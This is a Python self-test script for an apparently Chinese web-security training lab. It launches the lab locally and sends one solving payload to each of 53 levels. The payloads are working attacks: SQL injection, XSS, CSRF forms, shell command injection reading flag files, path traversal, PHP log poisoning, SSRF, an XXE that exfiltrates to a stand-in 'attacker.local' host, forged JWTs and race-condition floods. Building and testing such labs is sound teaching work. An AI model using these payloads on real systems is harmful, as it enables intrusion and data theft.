"""全量自测：对 53 关逐关执行预期攻击，断言服务端判定通关。

用法：python selftest.py
"""

from __future__ import annotations

import base64
import http.cookiejar
import threading
import sys
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from http.server import ThreadingHTTPServer

from lab import LEVELS
from lab import core, sim

PORT = 8123
BASE = f"http://127.0.0.1:{PORT}"

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def get(path, headers=None):
    req = urllib.request.Request(BASE + path, headers=headers or {})
    with opener.open(req, timeout=15) as r:
        return r.read().decode("utf-8", "replace")


def post(path, data, headers=None):
    body = urllib.parse.urlencode(data).encode()
    hdrs = {"Content-Type": "application/x-www-form-urlencoded"}
    hdrs.update(headers or {})
    req = urllib.request.Request(BASE + path, data=body, headers=hdrs, method="POST")
    with opener.open(req, timeout=15) as r:
        return r.read().decode("utf-8", "replace")


def raw_post_many(path, data, n=10):
    body = urllib.parse.urlencode(data).encode()

    def one(_):
        req = urllib.request.Request(
            BASE + path,
            data=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            method="POST",
        )
        with opener.open(req, timeout=20) as r:
            r.read()

    with ThreadPoolExecutor(max_workers=n) as ex:
        list(ex.map(one, range(n)))


def flag(lid):
    return LEVELS[lid].flag


STEPS = [
    ("sql-1", lambda: post("/lab/sql-1", {"u": "' OR 1=1 -- ", "p": "x"})),
    (
        "sql-2",
        lambda: post(
            "/lab/sql-2",
            {"id": "0 UNION SELECT name,value FROM secrets WHERE name='sql-2'"},
        ),
    ),
    (
        "sql-3",
        lambda: post(
            "/lab/sql-3",
            {"kw": "%' UNION SELECT 1,value FROM secrets WHERE name='sql-3' -- "},
        ),
    ),
    (
        "sql-4",
        lambda: post(
            "/lab/sql-4",
            {"id": "0 UNION SELECT name,value FROM secrets WHERE name='sql-4'"},
        ),
    ),
    (
        "sql-5",
        lambda: (
            post(
                "/lab/sql-5",
                {"nick": "' UNION SELECT value FROM secrets WHERE name='sql-5' -- "},
            ),
            get("/lab/sql-5"),
        ),
    ),
    ("xss-1", lambda: post("/lab/xss-1", {"q": "<img src=x onerror=alert(1)>"})),
    (
        "xss-2",
        lambda: post("/lab/xss-2", {"name": "a", "note": "<script>alert(1)</script>"}),
    ),
    ("xss-3", lambda: post("/api/xss-3/win", {})),
    (
        "csrf-1",
        lambda: post(
            "/lab/csrf-1",
            {"payload": '<img src="/csrf/set-email?slot=1&email=attacker@evil.example">'},
        ),
    ),
    (
        "csrf-2",
        lambda: post(
            "/lab/csrf-2",
            {
                "payload": '<form action="/csrf/transfer" method="POST">'
                '<input name="to" value="attacker"><input name="amount" value="100"></form>'
            },
        ),
    ),
    (
        "csrf-3",
        lambda: post(
            "/lab/csrf-3",
            {
                "payload": '<form action="/csrf/set-email" method="POST">'
                '<input name="slot" value="3"><input name="email" value="a@b.c">'
                f'<input name="_token" value="{core.STATE["victim"]["token"]}"></form>'
            },
        ),
    ),
    ("authz-1", lambda: get("/authz/admin")),
    ("authz-2", lambda: get("/lab/authz-2?id=5002")),
    ("authz-3", lambda: post("/lab/authz-3", {"nick": "x", "role": "admin"})),
    ("leak-1", lambda: get("/leak/backup.zip")),
    ("leak-2", lambda: get("/lab/leak-2?path=/nope")),
    ("leak-3", lambda: get("/leak/files/")),
    ("logic-1", lambda: post("/lab/logic-1", {"qty": "-1"})),
    ("logic-2", lambda: post("/lab/logic-2", {"step": "ship"})),
    ("logic-3", lambda: post("/lab/logic-3", {"price": "0.01"})),
    ("upl-1", lambda: post("/lab/upl-1", {"name": "a.phtml", "content": "x"})),
    (
        "upl-2",
        lambda: post("/lab/upl-2", {"name": "b.php", "ctype": "image/jpeg", "content": "x"}),
    ),
    ("upl-3", lambda: post("/lab/upl-3", {"name": "shell.php.php", "content": "x"})),
    (
        "cmd-1",
        lambda: post("/lab/cmd-1", {"host": "127.0.0.1; cat /flag-cmd-1.txt"}),
    ),
    (
        "cmd-2",
        lambda: post("/lab/cmd-2", {"host": "127.0.0.1;cat${IFS}/flag-cmd-2.txt"}),
    ),
    (
        "cmd-3",
        lambda: (
            post(
                "/lab/cmd-3",
                {"host": "127.0.0.1; cat /flag-cmd-3.txt > /var/www/html/out-cmd-3.txt"},
            ),
            get("/static/out-cmd-3.txt"),
        ),
    ),
    ("lfi-1", lambda: get("/lab/lfi-1?page=../../../flag-lfi-1.txt")),
    ("lfi-2", lambda: get("/lab/lfi-2?page=....//....//....//flag-lfi-2.txt")),
    (
        "lfi-3",
        lambda: get(
            "/lab/lfi-3?page=logs/access.log",
            {"User-Agent": "<?php system('/bin/cat /flag'); ?>"},
        ),
    ),
    ("ssrf-1", lambda: post("/lab/ssrf-1", {"url": "http://intranet.local/admin"})),
    ("ssrf-2", lambda: post("/lab/ssrf-2", {"url": "http://127.1/flag"})),
    (
        "ssrf-3",
        lambda: post("/lab/ssrf-3", {"url": "http://share.seclab.local/redirect"}),
    ),
    (
        "xxe-1",
        lambda: post(
            "/lab/xxe-1",
            {
                "xml": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///flag-xxe-1.txt">]><r>&x;</r>'
            },
        ),
    ),
    (
        "xxe-2",
        lambda: post(
            "/lab/xxe-2",
            {
                "xml": '<?xml version="1.0"?><!DOCTYPE r [\n'
                '<!ENTITY % f SYSTEM "file:///flag-xxe-2.txt">\n'
                '<!ENTITY send SYSTEM "http://attacker.local/?d=%f;">\n]>'
                "<r>&send;</r>"
            },
        ),
    ),
    (
        "xxe-3",
        lambda: post(
            "/lab/xxe-3",
            {
                "svg": '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY x SYSTEM "file:///flag-xxe-3.txt">]>'
                "<svg><desc>&x;</desc></svg>"
            },
        ),
    ),
    ("des-1", lambda: post("/lab/des-1", {"blob": "OBJ|User|name=x;role=admin"})),
    (
        "des-2",
        lambda: post(
            "/lab/des-2",
            {"blob": base64.b64encode(b"OBJ|User|name=x;role=admin").decode()},
        ),
    ),
    (
        "des-3",
        lambda: post(
            "/lab/des-3", {"blob": "OBJ|Cache|data=OBJ|Logger|cmd=cat /flag-des-3.txt"}
        ),
    ),
    ("ssti-1", lambda: post("/lab/ssti-1", {"text": "{{7*7}}"})),
    ("ssti-2", lambda: post("/lab/ssti-2", {"text": "{{app['fl'+'ag']}}"})),
    ("ssti-3", lambda: post("/lab/ssti-3", {"text": "{{order.user.profile.note}}"})),
    ("redirect-1", lambda: get("/lab/redirect-1?next=https://evil.example/x")),
    ("redirect-2", lambda: get("/lab/redirect-2?next=//evil.example/x")),
    ("redirect-3", lambda: get("/lab/redirect-3?next=https://seclab.local.evil.example/x")),
    ("jwt-1", lambda: post("/lab/jwt-1", {"cookie": "role=admin"})),
    (
        "jwt-2",
        lambda: post(
            "/lab/jwt-2", {"token": sim.jwt_encode({"sub": "x", "role": "admin"}, "", alg="none")}
        ),
    ),
    (
        "jwt-3",
        lambda: post(
            "/lab/jwt-3", {"token": sim.jwt_encode({"sub": "x", "role": "admin"}, sim.WEAK_KEY)}
        ),
    ),
    ("weak-1", lambda: post("/lab/weak-1", {"u": "guest", "p": "guest"})),
    ("weak-2", lambda: post("/lab/weak-2", {"u": "admin", "p": "admin123"})),
    (
        "weak-3",
        lambda: post("/lab/weak-3", {"u": "admin", "p": "letmein", "xff": "9.9.9.9"}),
    ),
    ("race-1", lambda: raw_post_many("/lab/race-1", {"code": "SIM-2026"})),
    ("race-2", lambda: raw_post_many("/lab/race-2", {"buy": "1"})),
    ("race-3", lambda: raw_post_many("/lab/race-3", {"amount": "100"})),
]


def main():
    server = ThreadingHTTPServer(("127.0.0.1", PORT), core.App)
    threading.Thread(target=server.serve_forever, daemon=True).start()

    total = len(LEVELS)
    print(f"注册关卡：{total}")
    fails = []
    for lid, step in STEPS:
        try:
            step()
        except Exception as e:
            fails.append((lid, f"请求异常 {e}"))
            print(f"  [ERR ] {lid}: {e}")
            continue
        ok = lid in core.STATE["passed"]
        print(("  [ OK ] " if ok else "  [FAIL] ") + lid)
        if not ok:
            fails.append((lid, "未判定通过"))

    covered = {lid for lid, _ in STEPS}
    missing = sorted(set(LEVELS) - covered)
    if missing:
        print(f"未被自测覆盖：{missing}")
        fails.append(("coverage", str(missing)))

    print("-" * 46)
    if fails:
        print(f"失败 {len(fails)} 项：")
        for lid, why in fails:
            print(f"  - {lid}: {why}")
        server.shutdown()
        sys.exit(1)
    print(f"全部通过：{len(STEPS)} 关")


if __name__ == "__main__":
    main()
